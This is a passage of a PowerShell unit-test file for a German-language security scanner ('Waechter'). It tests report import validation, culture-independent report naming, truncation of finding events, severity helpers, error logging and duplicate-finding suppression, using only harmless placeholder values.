        Assert-WaechterFalsch ([System.IO.File]::ReadAllText($pfad) -match '"Gekuerzt"') 'Bericht ohne Ereignisfeld Gekuerzt'
        $treffer = Find-WaechterFund -Funde $b.Funde -Ids @($f2.Id.ToUpperInvariant(), 'SYS-ffffffff')
        Assert-WaechterGleich 1 $treffer.Count 'Find-WaechterFund (Gross/Klein egal, Unbekanntes fehlt)'
    } finally { Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis); Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Bericht: Import prueft Format/Version/Produkt, verwirft ungueltige Funde' -Skript {
    $ordner = New-WaechterTestOrdner 'import'
    try {
        $gut = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O' -Wert 'Write-Output test' -OhneEreignis
        $kopf = [ordered]@{ Format = 'Waechter-Bericht'; FormatVersion = 1; Produkt = $script:WaechterTitel; Startzeit = '2026-01-05T10:00:00'; Modus = 'Scan' }
        $schreibe = {
            param([string]$Name, [hashtable]$Aenderung, [object[]]$Funde)
            $b = [ordered]@{}
            foreach ($schl in $kopf.Keys) { $b[$schl] = $kopf[$schl] }
            if ($null -ne $Aenderung) { foreach ($schl in $Aenderung.Keys) { $b[$schl] = $Aenderung[$schl] } }
            $b['Funde'] = $Funde
            $p = Join-Path $ordner $Name
            Export-WaechterJson -Objekt $b -Pfad $p
            return $p
        }
        $falsch = @(
            @{ Fall = 'fremdes Produkt'; Aenderung = @{ Produkt = 'Anderes Produkt' } }
            @{ Fall = 'Produkt fehlt'; Aenderung = @{ Produkt = $null } }
            @{ Fall = 'FormatVersion 2'; Aenderung = @{ FormatVersion = 2 } }
            @{ Fall = 'FormatVersion fehlt'; Aenderung = @{ FormatVersion = $null } }
            @{ Fall = 'Format anders geschrieben'; Aenderung = @{ Format = 'waechter-bericht' } }
        )
        foreach ($fall in $falsch) {
            $p = & $schreibe 'falsch.json' $fall.Aenderung @($gut)
            Assert-WaechterFehler { Import-WaechterBerichtJson -Pfad $p } ('Import muss ablehnen: ' + $fall.Fall)
            Assert-WaechterFalsch (Get-WaechterBerichtKopf -Pfad $p).Gueltig ('Kopf ungueltig: ' + $fall.Fall)
        }
        $liste = Join-Path $ordner 'liste.json'
        [System.IO.File]::WriteAllText($liste, '[1, 2]')
        Assert-WaechterFehler { Import-WaechterBerichtJson -Pfad $liste } 'JSON-Liste statt Bericht'
        Assert-WaechterGleich $null (Get-WaechterBerichtKopf -Pfad $liste) 'Kopf einer JSON-Liste'
        $kopie = {
            param([hashtable]$Aenderung)
            $h = [ordered]@{}
            foreach ($eig in $gut.PSObject.Properties) { $h[$eig.Name] = $eig.Value }
            foreach ($schl in $Aenderung.Keys) { $h[$schl] = $Aenderung[$schl] }
            return $h
        }
        $unbekannt = & $kopie @{ Id = 'SYS-1111111111111111'; Aktion = @{ Typ = 'Loeschen'; Pfad = 'C:\WaechterTest\x.txt' } }
        $ohneAktion = & $kopie @{ Id = 'SYS-2222222222222222' }
        $ohneAktion.Remove('Aktion')
        $kaputt = & $kopie @{ Id = 'SYS-3333333333333333'; Aktion = @{ Typ = 'Datei' } }
        $schwere = & $kopie @{ Id = 'SYS-4444444444444444'; Schwere = 'Sehr hoch' }
        $p = & $schreibe 'gemischt.json' $null @($gut, $unbekannt, $ohneAktion, $kaputt, $schwere, 'kein Fund')
        $b = Import-WaechterBerichtJson -Pfad $p
        Assert-WaechterGleich 1 @($b.Funde).Count 'nur der gueltige Fund bleibt'
        Assert-WaechterGleich $gut.Id $b.Funde[0].Id 'gueltiger Fund'
        Assert-WaechterWahr ($b.Funde[0].Aktion -is [hashtable]) 'Aktion als Hashtable'
        $idRlo = & $kopie @{ Id = ('SYS-6666666666666666' + [char]0x202E) }
        $idKelvin = & $kopie @{ Id = ('SYS-' + [char]0x212A + '777777777777777') }
        $klein = & $kopie @{ Id = 'SYS-8888888888888888'; Modul = 'system'; Schwere = 'info'; Aktion = @{ typ = 'keine' } }
        $schwereRlo = & $kopie @{ Id = 'SYS-9999999999999999'; Schwere = ('Info' + [char]0x202E) }
        $p = & $schreibe 'ids.json' $null @($idRlo, $idKelvin, $klein, $schwereRlo)
        $b = Import-WaechterBerichtJson -Pfad $p
        Assert-WaechterGleich 1 @($b.Funde).Count 'ungueltige Ids und Schwere mit U+202E verworfen'
        Assert-WaechterGleichExakt 'SYS-8888888888888888' $b.Funde[0].Id 'gueltiger Fund bleibt'
        Assert-WaechterGleichExakt 'System' $b.Funde[0].Modul 'Modul kanonisch'
        Assert-WaechterGleichExakt 'Info' $b.Funde[0].Schwere 'Schwere kanonisch'
        Assert-WaechterGleichExakt 'Keine' $b.Funde[0].Aktion['Typ'] 'Aktion.Typ kanonisch'
        $p = & $schreibe 'gross.json' @{ Produkt = 'ONIDEV SHIELD - Waechter-Engine' } @($gut)
        Assert-WaechterFehler { Import-WaechterBerichtJson -Pfad $p } 'Produkttitel in Grossbuchstaben'
        Assert-WaechterFalsch (Get-WaechterBerichtKopf -Pfad $p).Gueltig 'Kopf mit Titel in Grossbuchstaben ungueltig'
        $p = & $schreibe 'rlo.json' @{ Produkt = ($script:WaechterTitel + [char]0x202E) } @($gut)
        Assert-WaechterFehler { Import-WaechterBerichtJson -Pfad $p } 'Produkt mit U+202E'
        Assert-WaechterFalsch (Get-WaechterBerichtKopf -Pfad $p).Gueltig 'Kopf mit U+202E ungueltig'
        $leer = Join-Path $ordner 'ohne-funde.json'
        Export-WaechterJson -Objekt $kopf -Pfad $leer
        Assert-WaechterGleich 0 @((Import-WaechterBerichtJson -Pfad $leer).Funde).Count 'fehlende Funde = leer'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Bericht: Namen gregorianisch und eindeutig, neuester nach Startzeit/-Modus' -Skript {
    $ordner = New-WaechterTestOrdner 'kalender'
    $kultur = [System.Threading.Thread]::CurrentThread.CurrentCulture
    try {
        $k = New-WaechterKontext -Modus Scan -DatenOrdner (Join-Path $ordner 'daten') -KeineFragen
        $k.Startzeit = New-Object DateTime(2026, 1, 5, 10, 0, 0)
        foreach ($name in @('th-TH', 'ar-SA')) {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo($name)
            $kennung = New-WaechterKennung -Praefix 'q'
            Assert-WaechterWahr ($kennung -cmatch '^q-20[0-9]{6}-[0-9]{6}-[0-9a-f]{4}$') ('Kennung unter ' + $name + ': ' + $kennung)
        }
        [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('th-TH')
        $p1 = Export-WaechterBerichtJson -Funde @() -Kontext $k -DauerMs 1
        $p2 = Export-WaechterBerichtJson -Funde @() -Kontext $k -DauerMs 2
        Assert-WaechterGleich '2026-01-05T10:00:00' (Get-WaechterBerichtKopf -Pfad $p1).Startzeit 'Startzeit im Bericht gregorianisch'
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $kultur
        Assert-WaechterGleich 'Bericht_20260105_100000.json' ([System.IO.Path]::GetFileName($p1)) 'Name unter th-TH'
        Assert-WaechterGleich 'Bericht_20260105_100000_2.json' ([System.IO.Path]::GetFileName($p2)) 'zweiter Bericht derselben Sekunde ueberschreibt nicht'
        Assert-WaechterGleich $p2 (Get-WaechterNeuesterBericht) 'Gleichstand: groesserer Name'
        $berichte = Get-WaechterPfad -Art Berichte
        $k.Startzeit = New-Object DateTime(2026, 1, 5, 9, 0, 0)
        $null = Export-WaechterBerichtJson -Funde @() -Kontext $k -Pfad (Join-Path $berichte 'Bericht_25690105_090000.json')
        Assert-WaechterGleich $p2 (Get-WaechterNeuesterBericht) 'Startzeit entscheidet, nicht der Name'
        $k.Modus = 'ProjektScan'
        $k.Startzeit = New-Object DateTime(2026, 1, 5, 11, 0, 0)
        $projekt = Export-WaechterBerichtJson -Funde @() -Kontext $k
        Assert-WaechterGleich $projekt (Get-WaechterNeuesterBericht) 'neuester ueberhaupt'
        Assert-WaechterGleich $p2 (Get-WaechterNeuesterBericht -Modus 'Scan') 'neuester Scan'
        Assert-WaechterGleich $null (Get-WaechterNeuesterBericht -Modus 'Status') 'kein Bericht dieses Modus'
        [System.IO.File]::WriteAllText((Join-Path $berichte 'Bericht_20260105_120000.html'), 'x')
        $k.Startzeit = New-Object DateTime(2026, 1, 5, 12, 0, 0)
        $mitHtml = Export-WaechterBerichtJson -Funde @() -Kontext $k
        Assert-WaechterGleich 'Bericht_20260105_120000_2.json' ([System.IO.Path]::GetFileName($mitHtml)) 'vorhandene HTML-Datei'
        [System.IO.File]::WriteAllText((Join-Path $berichte 'Bericht_29991231_235959.json'), '{ kaputt')
        Export-WaechterJson -Objekt ([ordered]@{ Format = 'Waechter-Bericht'; FormatVersion = 1; Produkt = 'Anderes Produkt'; Startzeit = '2026-01-06T00:00:00'; Modus = 'Scan'; Zaehlung = @{}; Funde = @() }) -Pfad (Join-Path $berichte 'Bericht_20260106_000000.json')
        Export-WaechterJson -Objekt ([ordered]@{ Format = 'Waechter-Bericht'; FormatVersion = 2; Produkt = $script:WaechterTitel; Startzeit = '2026-01-06T00:00:01'; Modus = 'Scan'; Zaehlung = @{}; Funde = @() }) -Pfad (Join-Path $berichte 'Bericht_20260106_000001.json')
        Assert-WaechterGleich $mitHtml (Get-WaechterNeuesterBericht) 'kaputte/fremde Berichte ignoriert'
        Assert-WaechterGleich $p2 (Get-WaechterNeuesterBericht -Modus 'Scan') 'fremde Scan-Berichte ignoriert'
        $ohneModus = [ordered]@{ Format = 'Waechter-Bericht'; FormatVersion = 1; Produkt = $script:WaechterTitel; Startzeit = '2026-01-05T13:00:00'; Zaehlung = @{}
                                 Funde = @(@{ Id = 'SYS-5555555555555555'; Daten = @{ Modus = 'Scan'; Startzeit = '2026-01-05T23:00:00' } }) }
        $ohneModusPfad = Join-Path $berichte 'Bericht_20260105_130000.json'
        Export-WaechterJson -Objekt $ohneModus -Pfad $ohneModusPfad
        Assert-WaechterGleich $p2 (Get-WaechterNeuesterBericht -Modus 'Scan') 'Modus aus einem Fund zaehlt nicht'
        Assert-WaechterGleich $ohneModusPfad (Get-WaechterNeuesterBericht) 'Startzeit aus dem Kopf (13:00), nicht aus dem Fund'
    } finally {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $kultur
        Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis)
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Ereignis: fund-Ereignis gekappt, Fund und Bericht nicht' -Skript {
    $ind = [System.Collections.Generic.List[string]]::new()
    for ($i = 0; $i -lt 40; $i++) { $ind.Add(('ind-' + $i + '-' + ('y' * 400))) }
    $aktion = New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\WaechterTest\p\x.ps1' -Methode Zeilen -Details @{ DateiHash = ('a' * 64); Zeile = 1; Ausschnitt = ('Write-Output test ' * 600); Zeilen = @(1) }
    $f = New-WaechterFund -Modul Projekte -Kategorie 'Skriptdatei' -Schwere Mittel -Titel ('T' * 300) -Beschreibung ('B' * 2500) -Empfehlung ('E' * 2500) `
        -Ort ('C:\WaechterTest\' + ('o\' * 1300) + 'x.ps1') -Name ('N' * 600) -Wert 'Write-Output test' -Aktion $aktion -Indikatoren $ind.ToArray() `
        -Daten @{ Hinweis = ('d' * 9000) } -OhneEreignis
    $e = ConvertTo-WaechterFundEreignis -Fund $f
    Assert-WaechterWahr ($e.Gekuerzt -eq $true) 'Gekuerzt = true'
    Assert-WaechterGleich 200 $e.Titel.Length 'Titel 200'
    Assert-WaechterWahr ($e.Titel.EndsWith('...')) 'Titel endet mit ...'
    Assert-WaechterGleich 500 $e.Name.Length 'Name 500'
    Assert-WaechterGleich 2000 $e.Ort.Length 'Ort 2000'
    Assert-WaechterGleich 2000 $e.Beschreibung.Length 'Beschreibung 2000'
    Assert-WaechterGleich 2000 $e.Empfehlung.Length 'Empfehlung 2000'
    Assert-WaechterGleich 30 @($e.Indikatoren).Count 'hoechstens 30 Indikatoren'
    foreach ($x in $e.Indikatoren) { Assert-WaechterWahr ($x.Length -le 300) 'Indikator hoechstens 300 Zeichen' }
    Assert-WaechterGleich 'DateiBereinigen' $e.Aktion.Typ 'zu grosse Aktion: Typ bleibt'
    Assert-WaechterGleich 1 @($e.Aktion.Keys).Count 'zu grosse Aktion: nur Typ'
    Assert-WaechterGleich $null $e.Daten 'zu grosse Daten -> null'
    Assert-WaechterGleich $f.Id $e.Id 'Id unveraendert'
    Assert-WaechterGleich 300 $f.Titel.Length 'Fund.Titel ungekappt'
    Assert-WaechterGleich 40 @($f.Indikatoren).Count 'Fund.Indikatoren ungekappt'
    Assert-WaechterWahr ($f.Aktion.Details.Ausschnitt.Length -gt 8000) 'Fund.Aktion vollstaendig'
    Assert-WaechterGleich 9000 $f.Daten.Hinweis.Length 'Fund.Daten vollstaendig'
    Assert-WaechterGleich $null $f.PSObject.Properties['Gekuerzt'] 'Fund ohne Feld Gekuerzt'
    $roh = [pscustomobject]@{ Id = 'PROJ-0123456789abcdef'; Titel = 'T'; Wert = ('w' * 9000); Indikatoren = @('a'); Aktion = @{ Typ = 'Keine' }; Daten = @{ Kurz = 'x' } }
    $e2 = ConvertTo-WaechterFundEreignis -Fund $roh
    Assert-WaechterGleich 8000 $e2.Wert.Length 'Wert 8000'
    Assert-WaechterWahr ($e2.Gekuerzt -eq $true) 'Gekuerzt bei Wert'
    Assert-WaechterGleich 'x' $e2.Daten.Kurz 'kleine Daten bleiben'
    $klein = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Info -Titel 'Kurz' -Beschreibung 'B' -Ort 'O' -Indikatoren @('a', 'b') -Daten @{ Hinweis = 'h' } -OhneEreignis
    $e3 = ConvertTo-WaechterFundEreignis -Fund $klein
    Assert-WaechterWahr ($e3.Gekuerzt -eq $false) 'Gekuerzt = false'
    Assert-WaechterGleich 'Kurz' $e3.Titel 'Titel gleich'
    Assert-WaechterGleich 2 @($e3.Indikatoren).Count 'Indikatoren gleich'
    Assert-WaechterGleich 'h' $e3.Daten.Hinweis 'Daten gleich'
    $s = ('a' * 196) + [string][char]0xD83D + [string][char]0xDE00 + ('b' * 10)
    $g = Limit-WaechterText -Text $s -Max 200
    Assert-WaechterWahr ($g.Length -le 200 -and $g.EndsWith('...')) ('gekappt: ' + $g.Length)
    Assert-WaechterFalsch ([char]::IsHighSurrogate($g[$g.Length - 4])) 'kein halbes Ersatzzeichenpaar'
    $alterWriter = $script:WaechterEreignisWriter
    $alteAusgabe = $script:WaechterAusgabe
    $sw = New-Object System.IO.StringWriter
    try {
        $script:WaechterEreignisWriter = $sw
        $script:WaechterAusgabe = 'JsonStream'
        $null = New-WaechterFund -Modul Projekte -Kategorie 'Skriptdatei' -Schwere Mittel -Titel ('T' * 300) -Beschreibung 'B' -Ort 'C:\WaechterTest\ereignis.ps1' -Name 'n' `
            -Wert ('Write-Output test ' + [guid]::NewGuid().ToString('N'))
    } finally {
        $script:WaechterAusgabe = $alteAusgabe
        $script:WaechterEreignisWriter = $alterWriter
    }
    $zeilen = @($sw.ToString() -split "`r?`n" | Where-Object { $_ -ne '' })
    Assert-WaechterGleich 1 $zeilen.Count 'genau eine Ereigniszeile'
    Assert-WaechterWahr ($zeilen[0].StartsWith('@@AF@@')) 'Ereignis-Praefix'
    $ev = ConvertFrom-Json $zeilen[0].Substring(6)
    Assert-WaechterGleich 'fund' $ev.typ 'typ'
    Assert-WaechterGleich 200 ([string]$ev.fund.Titel).Length 'Titel im Ereignis gekappt'
    Assert-WaechterWahr ($ev.fund.Gekuerzt -eq $true) 'gekuerzt im Ereignis'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Schwere-Helfer' -Skript {
    Assert-WaechterGleich 'Hoch' (Get-WaechterMaxSchwere @('Info', 'Hoch', 'Mittel')) 'Max'
    Assert-WaechterGleich 'Mittel' (Step-WaechterSchwere -Schwere Hoch -Stufen -1) 'absenken'
    Assert-WaechterGleich 'Mittel' (Step-WaechterSchwere -Schwere Mittel -Stufen -2 -Minimum Mittel) 'Minimum'
    Assert-WaechterGleich 'Kritisch' (Step-WaechterSchwere -Schwere Kritisch -Stufen 1) 'Obergrenze'
    Assert-WaechterGleich 'Kritisch' (Get-WaechterSchwereAusPunkten 80) '80'
    Assert-WaechterGleich 'Hoch' (Get-WaechterSchwereAusPunkten 50) '50'
    Assert-WaechterGleich 'Mittel' (Get-WaechterSchwereAusPunkten 25) '25'
    Assert-WaechterGleich 'Niedrig' (Get-WaechterSchwereAusPunkten 10) '10'
    Assert-WaechterGleich 'Info' (Get-WaechterSchwereAusPunkten 9) '9'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Einzelpruefung: Fehler bricht nicht ab' -Skript {
    $vorher = $script:WaechterPruefFehler.Count
    $aus = @(
        Invoke-WaechterPruefung -Pruefung 'ok' -Block { 'a' }
        Invoke-WaechterPruefung -Pruefung 'kaputt' -Block { throw 'Testfehler' }
        Invoke-WaechterPruefung -Pruefung 'ok2' -Block { 'b' }
    )
    Assert-WaechterGleich 'a|b' ($aus -join '|') 'Ausgaben laufen durch'
    Assert-WaechterGleich ($vorher + 1) $script:WaechterPruefFehler.Count 'Fehler gezaehlt'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fehlersichtbarkeit: Elementfehler, Fehlerstrom und stderr werden log warnung' -Skript {
    $ErrorActionPreference = 'Continue'
    $fsLog = [System.Collections.Generic.List[string]]::new()
    function Write-WaechterStatus { param([Parameter(Position = 0)][AllowEmptyString()][string]$Text, [Parameter(Position = 1)][string]$Typ = 'Info', $Prozent, [switch]$Erzwingen)
        if ([string]::Equals($Typ, 'Warnung', [System.StringComparison]::Ordinal)) { $fsLog.Add($Text) }
    }
    $mitText = { param([string[]]$Teile) $n = 0; foreach ($z in $fsLog) { $alle = $true; foreach ($t in $Teile) { if ($z.IndexOf($t, [System.StringComparison]::Ordinal) -lt 0) { $alle = $false } }; if ($alle) { $n++ } }; return $n }
    $ordner = New-WaechterTestOrdner 'fehlersicht'
    $datenVorher = Get-WaechterPfad -Art Daten
    try {
        $k = New-WaechterKontext -Modus Scan -DatenOrdner (Join-Path $ordner 'daten') -KeineFragen -OhneStandardProjekte
        $fehlt = Join-Path $ordner 'fehlt.txt'
        $vorher = $script:WaechterPruefFehler.Count

        foreach ($i in 1) { try { Get-WaechterTestNichtDaF2 $i } catch { Write-WaechterElementFehler -Kontext $k -Pruefung 'F2' -Fehler $_ } }
        Assert-WaechterGleich 1 (& $mitText @('F2: Ein Eintrag liess sich nicht auswerten und wurde uebersprungen: ', 'Get-WaechterTestNichtDaF2', '(Test-Common.ps1, Zeile ')) 'F2: Warnung mit Meldung und Stelle'
        Assert-WaechterGleich $vorher $script:WaechterPruefFehler.Count 'F2 zaehlt nicht als fehlgeschlagene Pruefung'

        $aus = @(Invoke-WaechterPruefung -Pruefung 'F3' -Block { 'F3 vorher'; Get-WaechterTestNichtDaF3 })
        Assert-WaechterGleich 'F3 vorher' ($aus -join '|') 'F3: Ausgabe vor dem Abbruch bleibt'
        Assert-WaechterGleich 1 (& $mitText @("Pruefung 'F3' fehlgeschlagen: ", 'Get-WaechterTestNichtDaF3', 'Test-Common.ps1, Zeile ')) 'F3: Warnung mit Stelle'
        Assert-WaechterGleich ($vorher + 1) $script:WaechterPruefFehler.Count 'F3 in WaechterPruefFehler'

        $aus = @(Invoke-WaechterPruefung -Pruefung 'F4' -Block { $null = Get-Item -LiteralPath $fehlt; 'F4 weiter' })
        Assert-WaechterGleich 'F4 weiter' ($aus -join '|') 'F4: laeuft nach dem Fehler weiter'
        Assert-WaechterGleich 1 (& $mitText @('F4: Ein Eintrag liess sich nicht auswerten', 'fehlt.txt', 'Zeile ')) 'F4 als Warnung'
        Assert-WaechterGleich ($vorher + 2) $script:WaechterPruefFehler.Count 'F4 in WaechterPruefFehler'
        Assert-WaechterGleichExakt 'F4' $script:WaechterPruefFehler[$script:WaechterPruefFehler.Count - 1].Pruefung 'F4: Name der Pruefung'

        $aus = @(Invoke-WaechterPruefung -Pruefung 'F5' -Block { Write-Error 'Testfehler F5 eins'; Write-Error 'Testfehler F5 zwei'; 'F5 weiter' })
        Assert-WaechterGleich 'F5 weiter' ($aus -join '|') 'F5: laeuft weiter, Fehler nicht in der Ausgabe'
        Assert-WaechterGleich 1 (& $mitText @('F5: Ein Eintrag liess sich nicht auswerten', 'Testfehler F5 eins', '(Test-Common.ps1, Zeile ')) 'F5: erste Meldung als Warnung, Stelle = Zeile mit Write-Error'
        Assert-WaechterGleich 0 (& $mitText @('Testfehler F5 zwei')) 'F5: zweite nur gezaehlt'
        Assert-WaechterGleich ($vorher + 3) $script:WaechterPruefFehler.Count 'F5: genau ein Eintrag'
        $f5 = [string]$script:WaechterPruefFehler[$script:WaechterPruefFehler.Count - 1].Fehler
        Assert-WaechterWahr ($f5.StartsWith('Testfehler F5 eins', [System.StringComparison]::Ordinal) -and $f5.IndexOf('insgesamt 2 Fehler', [System.StringComparison]::Ordinal) -ge 0) ('F5: Eintrag mit Gesamtzahl: ' + $f5)

        $null = @(Invoke-WaechterPruefung -Pruefung 'F6' -Block { $null = @(1, 2) | Where-Object { Test-WaechterTestNichtDaF6 $_ }; 'F6 weiter' })
        Assert-WaechterWahr ((& $mitText @('F6', 'Test-WaechterTestNichtDaF6')) -ge 1) 'F6 als Warnung'
        Assert-WaechterGleich ($vorher + 4) $script:WaechterPruefFehler.Count 'F6 in WaechterPruefFehler'

        $aus = @(Invoke-WaechterPruefung -Pruefung 'F8 stderr' -Block { cmd.exe /d /c 'echo zeile1 1>&2 & echo zeile2 1>&2 & echo ok' })
        Assert-WaechterGleich 'ok' (($aus | ForEach-Object { ([string]$_).Trim() }) -join '|') 'stderr: Ausgabe laeuft durch'
        Assert-WaechterGleich 1 (& $mitText @('F8 stderr: ', '2 Zeile(n) auf stderr, erste: zeile1')) 'stderr: eine Warnung mit Zahl und erster Zeile'
        Assert-WaechterGleich 0 (& $mitText @('zeile2')) 'stderr: nicht jede Zeile einzeln'
        Assert-WaechterGleich ($vorher + 5) $script:WaechterPruefFehler.Count 'stderr: ein Eintrag'

        $warnVorher = $fsLog.Count
        $aus = @(Invoke-WaechterPruefung -Pruefung 'F0 ok' -Block { 'x'; $null = Get-Item -LiteralPath $fehlt -ErrorAction SilentlyContinue; try { Get-WaechterTestNichtDa0 } catch { } ; 'y' })
        Assert-WaechterGleich 'x|y' ($aus -join '|') 'ohne Fehler: Ausgabe'
        Assert-WaechterGleich ($vorher + 5) $script:WaechterPruefFehler.Count 'ohne Fehler (unterdrueckt/gefangen): kein Eintrag'
        Assert-WaechterGleich $warnVorher $fsLog.Count 'ohne Fehler: keine Warnung'

        foreach ($i in 1..3) { Write-WaechterElementFehler -Kontext $k -Pruefung 'F9 Summe' -Fehler ('Testfehler ' + $i) }
        Assert-WaechterGleich 1 (& $mitText @('F9 Summe: Ein Eintrag liess sich nicht auswerten')) 'Summe: erster sofort'
        Write-WaechterElementFehlerSumme -Kontext $k
        Assert-WaechterGleich 1 (& $mitText @('F9 Summe: insgesamt 3 Eintraege nicht ausgewertet (erster Fehler: Testfehler 1).')) 'Summe gemeldet'
        Assert-WaechterGleich 1 (& $mitText @('F5: insgesamt 2 Eintraege')) 'Summe auch fuer F5 (zwei Fehler)'
        Assert-WaechterGleich 0 (& $mitText @('F4: insgesamt')) 'keine Summe fuer einen einzelnen Fehler'
        $n = $fsLog.Count
        Write-WaechterElementFehlerSumme -Kontext $k
        Assert-WaechterGleich $n $fsLog.Count 'zweiter Aufruf meldet nichts doppelt'
        Write-WaechterElementFehler -Kontext $k -Pruefung 'F9 Summe' -Fehler 'Testfehler 4'
        Write-WaechterElementFehlerSumme -Kontext $k
        Assert-WaechterGleich 1 (& $mitText @('F9 Summe: insgesamt 4 Eintraege')) 'neue Fehler: neue Summe'
        $k2 = New-WaechterKontext -Modus Scan -DatenOrdner (Join-Path $ordner 'daten') -KeineFragen -OhneStandardProjekte
        Write-WaechterElementFehler -Kontext $k2 -Pruefung 'F9 Summe' -Fehler 'Testfehler neu'
        Assert-WaechterGleich 1 (& $mitText @('F9 Summe: Ein Eintrag liess sich nicht auswerten', 'Testfehler neu')) 'neuer Lauf: wieder sofort'
    } finally {
        if ([string]::IsNullOrEmpty($datenVorher)) { $datenVorher = Get-WaechterPfad -Art Basis }
        Set-WaechterDatenOrdner -Pfad $datenVorher
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Doppelmeldungen: Register-/Test-WaechterGemeldet' -Skript {
    $k = New-WaechterKontext -Modus Scan -KeineFragen
    $pfad = Join-Path (Get-WaechterPfad -Art Fixtures) 'gibt-es-nicht\Datei.EXE'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $pfad) 'vor der Registrierung unbekannt'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $pfad) 'erste Registrierung muss $true liefern'
    Assert-WaechterFalsch (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $pfad.ToLowerInvariant()) 'zweite Registrierung (andere Schreibweise) muss $false liefern'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $pfad.Replace('\', '/')) 'Schraegstriche werden normalisiert'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Registry -Schluessel $pfad) 'Art trennt die Namensraeume'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Registry -Schluessel 'HKEY_CURRENT_USER\Software\WaechterTest\X') 'Registry erste Registrierung'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Registry -Schluessel 'HKCU:\Software\WaechterTest\X\') 'Registry-Pfadformen werden normalisiert'
    $ort = 'HKCU:\Software\WaechterTest\Run'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Registry -Schluessel ($ort + '\' + 'Updater')) 'Wert registriert'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Registry -Schluessel 'HKEY_CURRENT_USER\Software\WaechterTest\Run\Updater') 'Wert in anderer Schreibweise'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Registry -Schluessel $ort) 'ganzer Schluessel ist damit nicht gemeldet'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Registry -Schluessel ($ort + '\' + 'Anderer')) 'anderer Wert'
    $k2 = New-WaechterKontext -Modus Scan -KeineFragen
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $pfad) 'neuer Kontext = neuer Lauf'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Doppelmeldungen nach Schwere: ein frueherer Fund unterdrueckt nur gleich schwere und leichtere, der schwerere kommt dazu' -Skript {
    $k = New-WaechterKontext -Modus Scan -KeineFragen
    $f = Get-WaechterPfad -Art Fixtures
    $nuget = Join-Path $f 'gibt-es-nicht\nuget.config'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Info) 'Projekte meldet Info'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Info) 'zweiter Info-Fund unterdrueckt'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Mittel) 'Mittel nicht unterdrueckt'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget) 'ohne Schwere (unbekannt = Kritisch) nicht unterdrueckt'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Mittel) 'Bibliotheken meldet Mittel dazu'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget.ToUpperInvariant() -Schwere Mittel) 'jetzt Mittel gemeldet (Schreibweise egal)'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Niedrig) 'leichtere bleiben unterdrueckt'
    Assert-WaechterFalsch (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Mittel) 'gleich schwer: nicht noch einmal'
    Assert-WaechterFalsch (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Info) 'leichter: nicht noch einmal, Rang bleibt'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Hoch) 'Hoch weiterhin nicht unterdrueckt'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere Kritisch) 'Kritisch kommt dazu'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget) 'nach Kritisch: auch ohne Schwere unterdrueckt'
    $alt = Join-Path $f 'gibt-es-nicht\alt.dll'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $alt) 'alt: erste Registrierung'
    foreach ($s in @('Info', 'Niedrig', 'Mittel', 'Hoch', 'Kritisch')) {
        Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $alt -Schwere $s) ('alt: unterdrueckt ' + $s)
        Assert-WaechterFalsch (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $alt -Schwere $s) ('alt: keine zweite Meldung ' + $s)
    }
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $alt) 'alt: ohne Schwere unterdrueckt'
